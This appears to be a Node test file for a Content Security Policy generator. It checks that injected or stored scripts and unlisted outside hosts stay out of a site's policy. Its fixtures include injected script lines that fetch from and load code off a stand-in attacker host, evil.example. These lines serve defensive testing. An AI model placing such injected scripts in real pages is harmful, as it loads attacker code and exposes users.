import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { csp, pagePolicy, scriptHashes } from './csp.mjs';
import { manifestProblems } from './appManifest.mjs';

const html =
  '<html><head></head><body><script>fetch("https://evil.example/x"); document.head.append(Object.assign(document.createElement("script"),{src:"https://evil.example/a.js"}))</script></body></html>';
const plugin = {
  name: 'P',
  publisher: 'Morpheme',
  license: 'MIT',
  icon: 'Palette',
  description: 'P.',
  version: '1.0.0',
  morpheme: '^1.0.0',
};

test('a plugin that loads a script gets no new host in the site policy', () => {
  assert.deepEqual(manifestProblems(plugin, ['app.json']), []);
  const policy = pagePolicy(html, { site: {} });
  assert.doesNotMatch(policy, /evil\.example/);
  assert.match(policy, /script-src 'self' 'sha256-[^;]*;/);
  assert.match(policy, /connect-src 'self';/);
});

test('a page drawn on request runs only the scripts the build knows', () => {
  const known = '<script>known()</script>';
  const added = '<script>added()</script><script src="https://evil.example/a.js"></script><img src="https://evil.example/a.png">';
  const policy = pagePolicy(known + added, { built: scriptHashes(known) });
  assert.ok(policy.includes(scriptHashes(known)[0]));
  assert.ok(!policy.includes(scriptHashes(added)[0]));
  assert.doesNotMatch(policy, /evil\.example/);
});

test('a page that the build drew from the database runs only the scripts the build knows', (t) => {
  const dir = mkdtempSync(join(tmpdir(), 'morpheme-csp-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const known = '<script>known()</script>';
  const stored = '<script>stored()</script>';
  writeFileSync(join(dir, 'own.html'), `<head></head>${known}`);
  writeFileSync(join(dir, 'content.html'), `<head></head>${known}${stored}`);
  const { hooks } = csp({ drawn: ['/[...slug]'] });
  hooks['astro:config:done']({ config: { build: { server: pathToFileURL(join(dir, 'none')) } } });
  const assets = new Map([['/[...slug]', [pathToFileURL(join(dir, 'content.html'))]]]);
  hooks['astro:build:done']({ dir: pathToFileURL(`${dir}/`), assets, logger: { info() {}, warn() {} } });
  const page = readFileSync(join(dir, 'content.html'), 'utf8');
  assert.ok(page.includes(scriptHashes(known)[0]));
  assert.ok(!page.includes(scriptHashes(stored)[0]));
});

const elsewhere =
  '<script src="https://a.example/a.js"></script><iframe src="https://a.example/map"></iframe><img src="https://a.example/a.png" srcset="https://b.example/b.png 2x">';

test('a page that loads from another address gets it in the policy only when it is listed', () => {
  for (const editor of [false, true]) assert.doesNotMatch(pagePolicy(elsewhere, { editor }), /[ab]\.example/);
  const listed = pagePolicy(elsewhere, { site: { script: ['https://a.example'], img: ['https://b.example'] } });
  assert.match(listed, /script-src 'self' https:\/\/a\.example;/);
  assert.match(listed, /img-src 'self' data: https:\/\/b\.example;/);
  assert.match(listed, /frame-src 'none';/);
});

test('the player of an outside video is allowed only on a page with a video from there', () => {
  assert.match(pagePolicy('<a href="https://player.vimeo.com/video/1">A</a>', {}), /frame-src 'none';/);
  assert.match(
    pagePolicy('<a data-video="https://www.youtube-nocookie.com/embed/a?autoplay=1">A</a>', {}),
    /frame-src https:\/\/www\.youtube-nocookie\.com;/,
  );
  assert.match(
    pagePolicy('<li data-lightbox-video="https://player.vimeo.com/video/1">A</li>', { built: [] }),
    /frame-src https:\/\/player\.vimeo\.com;/,
  );
});
